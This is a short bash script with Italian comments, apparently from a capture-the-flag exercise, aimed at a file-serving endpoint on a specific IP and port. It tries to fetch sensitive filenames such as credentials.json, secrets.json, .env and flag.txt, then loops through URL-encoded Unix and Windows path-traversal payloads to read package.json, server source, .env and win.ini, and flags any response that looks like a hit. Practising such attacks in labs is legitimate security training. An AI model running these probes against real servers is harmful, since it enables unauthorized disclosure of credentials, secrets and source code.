#!/bin/bash
# Testa l'handler /staging/<token>/<file>: altri filename + path traversal (Windows/Unix)
B="${B:-http://154.57.164.78:39263}"
BASE="${BASE:-/staging/bddee8fe06}"

echo "### altri filename nella dir ${BASE} ###"
for f in inventory.json config.json credentials.json creds.json secrets.json \
         flag.txt flag .env package.json app.js server.js index.js routes.js users.json; do
  printf "%-18s " "$f"
  curl -s -o /dev/null -w "%{http_code} %{size_download}b\n" "$B$BASE/$f"
done

echo
echo "### path traversal: segnalo HIT se status!=404 e size!=37 (esca) ###"
TRAV=(
 "..%2fopenapi.json"
 "..%2f..%2fpackage.json"
 "..%2f..%2f..%2fpackage.json"
 "..%2f..%2f..%2f..%2fpackage.json"
 "..%2f..%2f..%2f..%2f..%2fpackage.json"
 "..%5c..%5c..%5c..%5cpackage.json"
 "..%2f..%2f..%2fapp.js"
 "..%2f..%2f..%2fserver.js"
 "..%2f..%2f..%2findex.js"
 "..%2f..%2f..%2f.env"
 "..%2f..%2f..%2fflag.txt"
 "..%2f..%2f..%2f..%2fflag.txt"
 "..%2f..%2f..%2f..%2f..%2f..%2fwindows%2fwin.ini"
 "..%5c..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini"
)
for t in "${TRAV[@]}"; do
  read -r code size < <(curl -s -o /dev/null -w "%{http_code} %{size_download}" "$B$BASE/$t"; echo)
  if [[ "$code" != "404" && "$size" != "37" ]]; then
    echo "HIT  code=$code size=${size}b   ${t}"
  fi
done
echo "[i] Nessun HIT = handler non vulnerabile a traversal cosi'. Su un HIT: curl diretto per leggere."
